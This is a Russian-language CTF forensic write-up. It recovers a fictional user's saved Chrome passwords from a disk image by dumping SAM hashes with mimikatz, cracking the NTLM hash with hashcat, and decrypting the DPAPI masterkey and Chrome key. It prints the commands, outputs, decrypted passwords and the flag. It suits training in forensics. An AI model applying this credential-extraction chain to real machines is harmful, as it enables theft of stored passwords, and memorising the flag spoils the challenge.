# Прапорщик - Забвение | medium | forensic

## Информация

> Прапорщик Сергей спокойно спал и не ведал, что в это время вражеские шпионы использовали данные от его аккаунта, полученные в ходе хакерской атаки для взлома НАШЕГО СОВЕРШЕННО СЕКРЕТНОГО сайта. За проявленную халатность он был сослан в Сибирь, где вскоре был расстрелян. 
> 
> Помогите НКВД достать данные преждевременно покинувшего нас Сергея.
> Для задания используется тот же файл, что и для других Прапорщиков.
>  
> Файл: https://disk.yandex.ru/d/Is6Vp1fJT2eyog
> Пароль от архива: `?U[~?Oiy89\'6/jlm{t'@Fo<y"&!7zcQXWA.K4DVX}#ev}B%vA`

## Выдать участникам

Пароль от архива
## Описание

Достать все необходимые файлы для расшифровки паролей Chrome с помощью `mimikatz.exe`

## Решение

В описании написано, что они использовали какие-то данные от аккаунта от какого-то сайта, попробуем расшифровать пароли от Chrome:

Смонтируем диск, или используем autopsy и достанем следующие файлы:
- `C:\Windows\System32\config`:
	- `SAM`
	- `SYSTEM`
- `C:\Users\PraporSergey\AppData\Roaming\Microsoft\Protect`
	- `'SUID'\'masterkey'`, у нас - `S-1-5-21-690253355-3658202474-1697741447-1000\a8d37e1a-1653-40a3-8aad-e827d0c93678`
- `C:\Users\PraporSergey\AppData\Roaming\Chrome\`
	- `Local State`
	- `Default\Login Data`

Для начала получим NLTM хэши паролей пользователей:
```
mimikatz # lsadump::sam /system:SYSTEM /sam:SAM
Domain : WIN-2DI0I9AT22T
SysKey : 94449f864da106ea02e927d88a75dd32
Local SID : S-1-5-21-690253355-3658202474-1697741447

SAMKey : 4de66e458cea70471c2c8aebd0f903f7

RID  : 000001f4 (500)
User : Администратор
  Hash NTLM: 31d6cfe0d16ae931b73c59d7e0c089c0

RID  : 000001f5 (501)
User : Гость

RID  : 000003e8 (1000)
User : PraporSergey
  Hash NTLM: 73960a077c300edc91e9b9a3e8b8542f
```

Используя hashcat забрутим пароль используя хэш прапора из rockyou:
```
hashcat --force --hwmon-temp-abort=100 -m 1000 -a 0 '73960a077c300edc91e9b9a3e8b8542f' /usr/sha
re/wordlists/rockyou.txt

73960a077c300edc91e9b9a3e8b8542f:ilovecows

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 1000 (NTLM)
Hash.Target......: 73960a077c300edc91e9b9a3e8b8542f
Time.Started.....: Tue Sep  9 07:33:01 2025, (0 secs)
Time.Estimated...: Tue Sep  9 07:33:01 2025, (0 secs)
Kernel.Feature...: Pure Kernel
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
```

password: `ilovecows`

Используя полученный пароль, sid пользователя и файл зашифрованного masterkey, расшифруем его.
```
mimikatz # dpapi::masterkey /in:"a8d37e1a-1653-40a3-8aad-e827d0c93678" /sid:S-1-5-21-690253355-3658202474-1697741447-1000 /password:ilovecows

**MASTERKEYS**
  dwVersion          : 00000002 - 2
  szGuid             : {a8d37e1a-1653-40a3-8aad-e827d0c93678}
  dwFlags            : 00000005 - 5
  dwMasterKeyLen     : 000000b0 - 176
  dwBackupKeyLen     : 00000090 - 144
  dwCredHistLen      : 00000014 - 20
  dwDomainKeyLen     : 00000000 - 0
[masterkey]
  **MASTERKEY**
    dwVersion        : 00000002 - 2
    salt             : f7f21630a1a13a7522656378661da1d3
    rounds           : 000043f8 - 17400
    algHash          : 0000800e - 32782 (CALG_SHA_512)
    algCrypt         : 00006610 - 26128 (CALG_AES_256)
    pbKey            : 13b24571a4cd8df2caa69032bacb7e7a28aff4d66534992bb8aa38b76ccd94716ca3220737e36f52ffce1615016e92034767d630857b60044d6f92a1fea74817840702bed46fba4f9b530d5acfe894f6bb0d19d7124a4a3db3b5485996012fc8c4649154a95a60762493365437943251fbc1175308360bf7a27a698d612b4c8320b1af581af84db23ccb7ef6711134e8

[backupkey]
  **MASTERKEY**
    dwVersion        : 00000002 - 2
    salt             : 062157f00bc4f76536be0dc3c81f1d79
    rounds           : 000043f8 - 17400
    algHash          : 0000800e - 32782 (CALG_SHA_512)
    algCrypt         : 00006610 - 26128 (CALG_AES_256)
    pbKey            : 766651045dfbf787cb693d6f0929345c6edef695a7b5046f2637c2f5b47850df24768eead2935924a7ef9edc75f5d961ec87deaecbe73d7e65d9e49d04abcbe59bb0009f2bfd1f39062bba5b17e61d5ff345ae8826e21015414a9f031dc3a5f2c78c65efe03c2c509c8616e25a18f1e4

[credhist]
  **CREDHIST INFO**
    dwVersion        : 00000003 - 3
    guid             : {c785cf54-937e-493c-8101-0368cca1d7cb}



[masterkey] with password: ilovecows (normal user)
  
  key : 64d5ff5e496b570b236269fc257522f022279cafd9ea152086e67f26d1f88653667b94f7bc0b6cfeedb449e4b66094baa99d596524a1c06dff2b7ab9df002945
  sha1: 2bab408dc62548f2dbe50a3be66b9eb2888639f9

```

masterkey: `64d5ff5e496b570b236269fc257522f022279cafd9ea152086e67f26d1f88653667b94f7bc0b6cfeedb449e4b66094baa99d596524a1c06dff2b7ab9df002945`

Из файла `LocalState` извлечем параметр \["os_crypt"]\["encrypted_key"], декодируем из base64, уберем префикс 'DPAPI' (5 байт)  и сохраним в файл:

```python
import base64  
  
ENCRYPTED_KEY_B64 = "RFBBUEkBAAAA0Iyd3wEV0RGMegDAT8KX6wEAAAAaftOoUxajQIqt6CfQyTZ4AAAAAAIAAAAAABBmAAAAAQAAIAAAAB0hrDWOnSQaAkfX5xrT69hHbtiBwD7BiKEwhJHDxy0PAAAAAA6AAAAAAgAAIAAAAPkATBDa8DZTrPNB7d11q1ckDG5rDG5iZqse083gc9RHMAAAAK17zZXgZCFbWsG8mSnLYCuNGaF1O3jyZ69ngjVOvdwRNkRYeGeLJ+weLYAaFyyf40AAAAC8oXbwsy34jz6OVTil+iAYyRHdM3SIZlWk95ltUfb9tz7FxA6n2ISzBz03oKY/jNRUXpO1E73NcBUt4WHIjBcC"  
OUTPUT_FILE = "a.bin"  
  
def extract_aes_blob(b64_string, out_file):  
    blob = base64.b64decode(b64_string)  
  
    aes_blob = blob[5:]  
  
    with open(out_file, "wb") as f:  
        f.write(aes_blob)  
  
extract_aes_blob(ENCRYPTED_KEY_B64, OUTPUT_FILE)
```

Используя этот файл и полученный masterkey, извлечем ключ для шифрования AES

```
dpapi::blob /in:a.bin /masterkey:64d5ff5e496b570b236269fc257522f022279cafd9ea152086e67f26d1f88653667b94f7bc0b6cfeedb449e4b66094baa99d596524a1c06dff2b7ab9df002945

**BLOB**
  dwVersion          : 00000001 - 1
  guidProvider       : {df9d8cd0-1501-11d1-8c7a-00c04fc297eb}
  dwMasterKeyVersion : 00000001 - 1
  guidMasterKey      : {a8d37e1a-1653-40a3-8aad-e827d0c93678}
  dwFlags            : 00000000 - 0 ()
  dwDescriptionLen   : 00000002 - 2
  szDescription      :
  algCrypt           : 00006610 - 26128 (CALG_AES_256)
  dwAlgCryptLen      : 00000100 - 256
  dwSaltLen          : 00000020 - 32
  pbSalt             : 1d21ac358e9d241a0247d7e71ad3ebd8476ed881c03ec188a1308491c3c72d0f
  dwHmacKeyLen       : 00000000 - 0
  pbHmackKey         :
  algHash            : 0000800e - 32782 (CALG_SHA_512)
  dwAlgHashLen       : 00000200 - 512
  dwHmac2KeyLen      : 00000020 - 32
  pbHmack2Key        : f9004c10daf03653acf341eddd75ab57240c6e6b0c6e6266ab1ed3cde073d447
  dwDataLen          : 00000030 - 48
  pbData             : ad7bcd95e064215b5ac1bc9929cb602b8d19a1753b78f267af6782354ebddc1136445878678b27ec1e2d801a172c9fe3
  dwSignLen          : 00000040 - 64
  pbSign             : bca176f0b32df88f3e8e5538a5fa2018c911dd3374886655a4f7996d51f6fdb73ec5c40ea7d884b3073d37a0a63f8cd4545e93b513bdcd70152de161c88c1702

 * volatile cache: GUID:{a8d37e1a-1653-40a3-8aad-e827d0c93678};KeyHash:2bab408dc62548f2dbe50a3be66b9eb2888639f9
 * masterkey     : 64d5ff5e496b570b236269fc257522f022279cafd9ea152086e67f26d1f88653667b94f7bc0b6cfeedb449e4b66094baa99d596524a1c06dff2b7ab9df002945
description :
data: 96 e3 60 be 86 25 2e 84 bc 70 4c 5d a2 88 b1 09 d2 6b 81 9d 8a ad 00 5f 2f 50 eb 22 89 34 bf 05
```

Ключ для шифрования - секция `data`

Наконец, используя полученный ключ (надо удалить пробелы) и файл `Login Data`(sqlite db), извлечем из него логины, пароли и расшифруем их:

```
mimikatz # dpapi::chrome /in:"Login Data" /unprotect /key:"96e360be86252e84bc704c5da288b109d26b819d8aad005f2f50eb228934bf05"

URL     : http://hf89712t3ghjadso7i8f1.online/ ( http://hf89712t3ghjadso7i8f1.online/login )
Username: PraporSergey1906
 * using BCrypt with AES-256-GCM
Password: GOCTF{Chr0m3_P4sSw0rd_M1m1k4tz_Unl0ck}

URL     : http://discord.ru/ ( http://discord.ru/ )
Username: PraporSergey1906
 * using BCrypt with AES-256-GCM
Password: LookingForWifeWithOwnIsba

URL     : http://www.rpc-nt.ru/ ( http://www.rpc-nt.ru/Login.aspx )
Username: PraporSergey1906
 * using BCrypt with AES-256-GCM
Password: MySquadEatsAllKasha

URL     : http://www.russianrockets.ru/ ( http://www.russianrockets.ru/ )
Username: PraporSergey1906
 * using BCrypt with AES-256-GCM
Password: SendMoreVodkaNotSocks

URL     : https://www.zatvor.ru/ ( https://www.zatvor.ru/ )
Username: PraporSergey1906
 * using BCrypt with AES-256-GCM
Password: WhyIsBabushkaOnThisSite
```
## Флаг
`GOCTF{Chr0m3_P4sSw0rd_M1m1k4tz_Unl0ck}`